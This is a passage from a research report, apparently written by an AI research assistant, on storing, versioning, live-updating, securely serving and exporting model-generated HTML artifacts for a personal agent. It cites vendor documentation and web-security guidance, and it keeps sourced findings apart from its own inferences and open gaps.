- WhatsApp (Cloud API document size limits), Slack (file upload flow, unfurl behaviour) and email (attachment vs link practice) were not researched from primary sources; nothing above should be read as covering them.
- The `web_app` field of `InlineKeyboardButton`/`WebAppInfo` (HTTPS requirement, private-chat restriction) was not reached in the Bot API page; unverified.
- No sourced survey of how other personal-agent projects (beyond OpenClaw) deliver artifacts into chat channels.
- Signed-URL constructions (HMAC of path + expiry vs random token in a DB row) were not sourced; for one owner a random token row is simpler and gives revocation for free, but that is my judgment.

## 5. Storage and versioning choices

### Takeaway

Products converge on linear version history where every model edit creates a new full version and restore appends a new version rather than rewinding. At personal scale, full snapshots are cheap; SQLite's own guidance puts the DB-vs-file crossover near 100 KB per blob.

### Cited Findings

- Claude: edits made by asking Claude create a new version, "Claude makes the edit and saves a new version", with Undo to reverse; editing an earlier chat message "can replace it and everything after it". — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- ChatGPT Canvas: version arrows in the toolbar let you "see previous versions as well as restore these versions"; a "Show changes" button shows "additions and deletions for both documents and code" (search summary of the help article). Community posts report cases of lost or removed version history; these are user reports. — [OpenAI help: canvas](https://help.openai.com/en/articles/9930697-what-is-the-canvas-feature-in-chatgpt-and-how-do-i-use-it); [OpenAI community thread](https://community.openai.com/t/canvas-overwrites-work-without-warning-major-issue-for-creators/1231713)
- v0: each time v0 updates code from a message it creates a new version; direct manual code edits do not; "Restoring creates a new, most recent version using the restored code to maintain a linear version history" (search summary of docs). — [v0 docs: versions](https://v0.app/docs/versions)
- Bolt: a Version history panel to "Browse, preview, label, and restore older versions of your project automatically saved by Bolt"; restoring does not change the project's databases (search summary). — [Bolt support: rollback and backup](https://support.bolt.new/building/using-bolt/rollback-backup)
- SQLite: "For BLOBs smaller than 100KB, reads are faster when the BLOBs are stored directly in the database file. For BLOBs larger than 100KB, reads from a separate file are faster"; page size 8192 or 16384 is best for large BLOB I/O; "your mileage may vary". — [SQLite: Internal Versus External BLOBs](https://www.sqlite.org/intern-v-extern-blob.html)
- OpenClaw keeps canvas content as plain files per session on disk (`.../OpenClaw/canvas/<session>/...`) with `index.html` as the root, and reloads on file change; no versioning is described. — [OpenClaw mac canvas doc (npm mirror)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md)
- Claude's per-artifact data limits give a sense of vendor sizing: 100 MB / 25,000 documents of storage; uploads 20 MB each, 2 MB for SVG, 1 GB total. — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)

### Inferences

- Trade-offs for a single SQLite node (reasoning, with the one sourced number being the 100 KB crossover):
  - Full snapshot row per version: simplest; restore, diff-on-read and "share version N" are each a single read; backup is the DB file. Cost is size: a 50 KB HTML page edited 100 times is about 5 MB, which is negligible for one person.
  - Stored diffs: save space the single owner does not need and make every read depend on a chain; a corrupt link loses everything after it. Diffs are better computed at display time from two snapshots (what Canvas's "Show changes" presents).
  - Content-addressed blobs (hash-named files or a blob table keyed by hash, plus a manifest per version): earns its keep only for multi-file artifacts and binaries, where an edit to one file should not copy a 10 MB image again. It is the natural step up once artifacts have assets, and fits the 100 KB rule (small text inline, large binaries as files).
  - Git repo per workspace: gives diff/branch/history for free and suits file-tree artifacts an agent edits with file tools, but adds a second source of truth beside SQLite, a binary dependency, and awkward transactional coupling with the DB rows that reference it.
  - Plain files with snapshot-on-write: matches how an agent with a filesystem already works (OpenClaw) and makes live reload trivial, but history and metadata then live outside the DB unless a row is written per snapshot.
- The product pattern worth copying is behavioural, not structural: (1) every model edit is a new immutable version; (2) restore appends a copy as the newest version (v0's rule) so history stays linear and nothing is ever destroyed by undo; (3) chat messages reference the version they produced, so re-opening an old message shows that version.
- Manual edits by the owner are the awkward case: v0 does not version them at all. Debounced or explicit-save versions avoid a version per keystroke.

### Gaps

- Vercel ai-chatbot's schema was not retrieved. From memory (unverified) its `Document` table keys rows by `(id, createdAt)` and stores full content per version; the writer should not cite this without checking the repo.
- LibreChat and Open WebUI artifact storage (they appear to derive artifacts from message content rather than store them separately) was not verified.
- Google Docs-style operation-log history was not researched; it targets concurrent human editing, which a single-owner model-edited artifact does not have.
- No source gave real numbers on artifact sizes or version counts in practice.

## 6. Live update while generating or after an edit

### Takeaway

Do not re-create the iframe per chunk. The working patterns are: keep one iframe document alive and push updates into it, defer mounting scripted content until the document is complete, and for post-edit refresh use a notification (WebSocket/SSE) that triggers a reload.

### Cited Findings

- Chrome's guidance for streamed LLM output: re-parsing the whole accumulated HTML on every chunk has "two important challenges, security and performance"; "Instead, use a streaming parser, which processes incoming chunks individually and holds back the output until it's clear" (search summary of the article). — [Chrome for Developers: render streamed LLM responses](https://developer.chrome.com/docs/ai/render-llm-responses)
- LobeHub's HTML preview component: "The iframe is loaded _once_ and never reloads during a streaming session"; body updates are sent by postMessage, avoiding white flashes, script restarts and height jitter. Its default mode mounts live for script-less content and defers "until `</html>`" for content containing a `<script>` tag, because partial scripts re-run on each chunk; head resources are mounted only when complete because partial CDN URLs 404 mid-stream (search summary of docs). — [LobeHub UI: HtmlPreview](https://ui.lobehub.com/components/html-preview)
- Smashing Magazine (May 2026) attributes streaming flicker to the rebuild-everything pattern and reports it disappears when updates are incremental (search summary). — [Smashing Magazine](https://smashingmagazine.com/2026/05/designing-stable-interfaces-streaming-content/)
- MCP Apps streams tool arguments to the view as `ui/notifications/tool-input-partial` before the final `tool-input` and `tool-result`, i.e. the view receives data updates rather than new HTML. — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- OpenClaw canvas host: with `liveReload: true` (default) it watches the root directory (chokidar), injects a WebSocket client into served HTML, and broadcasts "reload" on a `/__openclaw__/ws` path when files change (search summary of third-party mirrors; ports and paths vary by version). The macOS panel "auto-reloads when local canvas files change". — [dev.to OpenClaw deep dive](https://dev.to/wonderlab/openclaw-deep-dive-6-node-host-canvas-and-sub-agents-4d32); [OpenClaw mac canvas doc (npm mirror)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md)
- Claude Code artifacts are described as "a live interactive page at a private URL" that updates as the session continues. — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)

### Inferences

- Smallest workable scheme: while the model is still writing, show the source streaming as code (or a "building" state) and mount the rendered iframe once, when the version is complete. This avoids broken partial markup, half-loaded scripts and flicker entirely, at the cost of no live visual preview. LobeHub's "defer when there is a script" rule is the refinement if live preview of static HTML is wanted.
- After an edit, the unit of update is "new version id". The host already has a stream to the server for chat; one event carrying `(artifactId, versionId)` lets web and Android swap the iframe's content. No file watcher is needed when versions are DB rows; watchers belong to the files-on-disk storage design.
- DOM morphing (morphdom/idiomorph-style) inside the frame preserves scroll and input state across edits but requires a script shell in every artifact and behaves unpredictably with artifact scripts that have already mutated the DOM. A full reload per version is simpler and predictable; scroll restoration can be handled by the shell. No source in this session evaluated morphing for artifacts, so this is judgment.
- Replacing `srcdoc` on an existing sandboxed iframe causes a full navigation of that frame; it is flicker-prone only when done per chunk, not per version.

### Gaps

- No primary source found on how Claude or ChatGPT implement streaming preview of artifacts/canvas.
- No source comparing morphing versus reload for generated HTML.
- The Chrome and LobeHub pages were seen only through search summaries.

## 7. Multi-file artifacts, assets and binaries (serving, MIME sniffing, size limits)

### Takeaway

Serve an artifact's files under one path root so relative URLs work, resolve every path inside that root, and send explicit types with `nosniff`. Non-HTML files should be made inert by headers; HTML gets the sandbox header.

### Cited Findings

- Headers Google recommends for user content that should not execute: a well-known inactive `Content-Type` ("When in doubt, `application/octet-stream` is a safe choice"); `X-Content-Type-Options: nosniff`; `Content-Disposition: attachment; filename="download"`; `Content-Security-Policy: sandbox`; `Content-Security-Policy: default-src 'none'`; `Cross-Origin-Resource-Policy: same-site`. With these the response "can only be loaded as a subresource by your application, or downloaded as a file by the user", described as a "generally sufficient defense against XSS". Optional extras: `frame-ancestors 'none'`, and an isolated subdomain with COOP `same-origin` and COEP `require-corp`. — [web.dev](https://web.dev/articles/securely-hosting-user-data)
- web.dev groups SVG with HTML as active content needing the sandbox treatment. Claude caps SVG uploads at 2 MB versus 20 MB for other files. — [web.dev](https://web.dev/articles/securely-hosting-user-data); [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- OpenClaw serves per-session files by path under a session root (`openclaw-canvas://<session>/<path>`, root maps to `index.html`), and "blocks directory traversal"; its HTTP canvas host is reported to verify with open + realpath that each path stays inside the root, guarding against traversal and symlink escape, with a test for it (the realpath detail is from a search summary of third-party mirrors). — [OpenClaw mac canvas doc (npm mirror)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md); [dev.to OpenClaw deep dive](https://dev.to/wonderlab/openclaw-deep-dive-6-node-host-canvas-and-sub-agents-4d32)
- A `srcdoc` document resolves relative URLs against the embedding page's URL, not against any artifact root. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Claude's observed artifact CSP uses `default-src 'self'` and `connect-src 'self'` on a per-artifact origin, i.e. an artifact may load and fetch its own files but nothing else. — [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Office-document previews are their own XSS surface: Open WebUI CVE-2026-45318 came from rendering Office/Excel/DOCX preview HTML without sanitisation (search summary). — [GitLab advisory DB CVE-2026-45318](https://advisories.gitlab.com/pypi/open-webui/CVE-2026-45318/)
- Size reference points: Claude 20 MB per uploaded file, 1 GB per artifact; Telegram 50 MB per bot upload. — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them); [Telegram Bot API](https://core.telegram.org/bots/api)

### Inferences

- There is a real tension between the one-domain sandbox and multi-file artifacts. An opaque-origin document has no "self" to load sibling files from: with `Content-Security-Policy: sandbox` on `/a/<id>/v/<n>/index.html`, requests for a sibling data.csv file are cross-origin from an origin of `null`, carry no cookies, and `'self'` in CSP does not match. Ways through, smallest first:
  1. Single-file artifacts only: inline CSS/JS, data as embedded JSON, images as `data:` URLs. Zero serving complexity; fine for most charts and small apps; breaks down for large data and binaries.
  2. Assets through the bridge: the artifact asks the host for `asset(name)` over postMessage and receives bytes or a blob. Keeps `connect-src 'none'`.
  3. Path-based serving where the path itself is the credential: `/a/<unguessable-token>/...` serves files without cookies, with CORS `Access-Control-Allow-Origin: *` or `null` for that prefix, and the CSP lists that exact prefix in `img-src`/`connect-src`. Relative URLs then work, at the price of treating the token as a capability URL (section 4 rules) and of a CSP that allows requests to one path on the app's host (which the artifact could use to send data to the server's logs, though not to a third party).
     Claude avoids the problem by giving each artifact a real origin; that is the concrete thing the second domain buys beyond isolation.
- Generated binaries (PDF, XLSX, PPTX) are not rendered by the artifact frame at all; they are files with a download route and should get the inert header set above. Previewing them by converting to HTML re-creates the untrusted-HTML problem (the Open WebUI case), so the converted preview must go through the same sandbox as any artifact.
- Model-written SVG must be treated as HTML (it can carry script): render via `<img>` (script does not run in image context, per my knowledge, not sourced here) or inside the sandbox, never inline into the app DOM.
- Always set `Content-Type` from a server-side allowlist keyed by file extension, never from model-supplied metadata, and send `nosniff` on every artifact route.

### Gaps

- No source directly documents the opaque-origin subresource behaviour described in the first inference; it follows from the same-origin model and should be confirmed by a small test before the design depends on option 3.
- No vendor documents how multi-file artifacts are bundled and routed internally (beyond the Claude CSP observation).
- MDN pages for `X-Content-Type-Options` and `Content-Disposition` were not fetched; the web.dev article is the only source for those headers here.

## 8. Exporting and portability

### Takeaway

Export is type-specific conversion plus "download the source". Vendors offer document formats for documents, standalone HTML for designs, and copy/download for code; download initiated from inside an artifact goes through a host confirmation.

### Cited Findings

- Claude exports: Docs to Word, PDF, Markdown, HTML, plain text, Google Docs; decks to PowerPoint or PDF or Google Slides; designs as .zip, PDF, PowerPoint or standalone HTML; animations as MP4; legacy artifacts: view code, copy, download. Remix of a published legacy artifact copies the code into a new chat; "Your version is separate." — [Claude help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- ChatGPT Canvas exports general documents to PDF, Markdown and Word via a Download button (search summary of the help article; one community post disputes availability across clients). — [OpenAI help: canvas](https://help.openai.com/en/articles/9930697-what-is-the-canvas-feature-in-chatgpt-and-how-do-i-use-it)
- MCP Apps has a `ui/download-file` request from view to host, and "Host SHOULD show a confirmation dialog before initiating the download". — [MCP Apps draft spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/draft/apps.mdx)
- In the iframe sandbox, downloads need `allow-downloads`, and `window.print()` needs `allow-modals`. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Telegram Mini Apps offer `downloadFile(url, file_name)` with a native confirmation popup. — [Telegram Mini Apps](https://core.telegram.org/bots/webapps)
- OpenClaw's agent can take a `snapshot` of the canvas. — [OpenClaw mac canvas doc (npm mirror)](https://cdn.jsdelivr.net/npm/openclaw@2026.5.7/docs/platforms/mac/canvas.md)

### Inferences

- If artifacts are single-file HTML by construction (section 7, option 1), "download" is the export and the file is fully portable: it opens from disk with no server. That is a strong argument for single-file as the default shape and multi-file as the exception.
- Because the sandbox withholds `allow-downloads` and `allow-modals` by default, download and print are best offered by the host UI around the frame (the host has the bytes already), not by script inside it. Print-to-PDF from the host can open the sandbox-header URL in a new tab and call the browser's print there, or render server-side with a headless browser if a PDF/screenshot is needed for messaging channels; the headless route is a heavier dependency.
- An artifact that uses bridge capabilities (storage, tools) is not portable as a file; export should either embed a frozen copy of its data or say plainly that the downloaded file is a static shell.

### Gaps

- No sources found on single-file HTML bundling tools or practice for generated artifacts (inlining assets, size effects).
- No source on server-side HTML-to-PDF/screenshot rendering choices for self-hosters (headless Chromium cost on a small server).
